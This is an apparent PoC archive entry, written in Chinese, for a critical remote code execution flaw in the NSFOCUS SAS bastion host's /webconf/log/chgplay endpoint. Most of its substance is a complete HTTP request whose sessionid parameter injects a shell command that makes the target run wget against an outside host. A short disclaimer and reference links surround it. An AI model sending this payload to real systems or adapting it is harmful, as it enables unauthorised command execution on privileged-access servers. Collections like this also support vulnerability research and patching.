---
title: 绿盟SAS堡垒机 /webconf/log/chgplay 远程代码执行漏洞
cve: ''
severity: 严重
type: 远程代码执行
vendor: 绿盟
product: 绿盟SAS堡垒机
published: '2023-11-03'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/d5186356-0a88-4db3-818e-9e303fc58c96
biupoc_url: https://poc.biu.life/ti/OTwakhHyQtI3gbBRNt_D42V-7QoG_H6fYz5-m8IdawwVHXBjK1kp-AdYQTOLoILrk9wcGUk_qe1H3AQVZPSXPm4REElu1lxcEbTAm0RO_TVOht5zcaj_Sl3aEQ
references:
- https://www.ddpoc.com/DVB-2023-5366.html
- https://stack.chaitin.com/vuldb/detail/fc228855-e3f2-42d8-a5d5-6b05f0e6eee1
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://bdziyi.com/56908/
- https://blog.anhunsec.cn/fx/23.html
- https://www.tutusec.com/917.html
- https://www.nsfocus.com.cn/html/2023/592_0811/72.html
- https://www.saury.net/poc-navigation
- https://avd.aliyun.com/detail?id=AVD-2023-1678143
---

# 绿盟SAS堡垒机 /webconf/log/chgplay 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OTwakhHyQtI3gbBRNt_D42V-7QoG_H6fYz5-m8IdawwVHXBjK1kp-AdYQTOLoILrk9wcGUk_qe1H3AQVZPSXPm4REElu1lxcEbTAm0RO_TVOht5zcaj_Sl3aEQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程代码执行
- **影响产品**：绿盟SAS堡垒机
- **收录日期**：2023-11-03
- **PoC 状态**：Public

## 描述

绿盟SAS堡垒机 /webconf/log/chgplay 远程代码执行漏洞

## PoC

```http
GET /webconf/log/chgplay?cat=espc&sid=7473a85e535405e7bd991cb82b2f134c&status=charset&speed=10&sessionid=%3Bwget+http%3A%2F%2F10.11.12.24%3A8080%2FU1c2d98aa5ae03289.aF168a5a%3B HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br, zstd
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Cache-Control: max-age=0
Connection: keep-alive
Cookie: sl-session=Un5KfxZfzGi33CofCdpZ+w==;
Sec-Ch-Ua: "Chromium";v="134", "NotA-Brand";v="24", "Google Chrome";v="134"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2023/2023_绿盟sas堡垒机-webconf-log-chgplay-远程代码执行漏洞.http`](../../pocs/2023/2023_绿盟sas堡垒机-webconf-log-chgplay-远程代码执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/d5186356-0a88-4db3-818e-9e303fc58c96
- https://www.ddpoc.com/DVB-2023-5366.html
- https://stack.chaitin.com/vuldb/detail/fc228855-e3f2-42d8-a5d5-6b05f0e6eee1
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20Exec%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://bdziyi.com/56908/
- https://blog.anhunsec.cn/fx/23.html
- https://www.tutusec.com/917.html
- https://www.nsfocus.com.cn/html/2023/592_0811/72.html
- https://www.saury.net/poc-navigation
- https://avd.aliyun.com/detail?id=AVD-2023-1678143
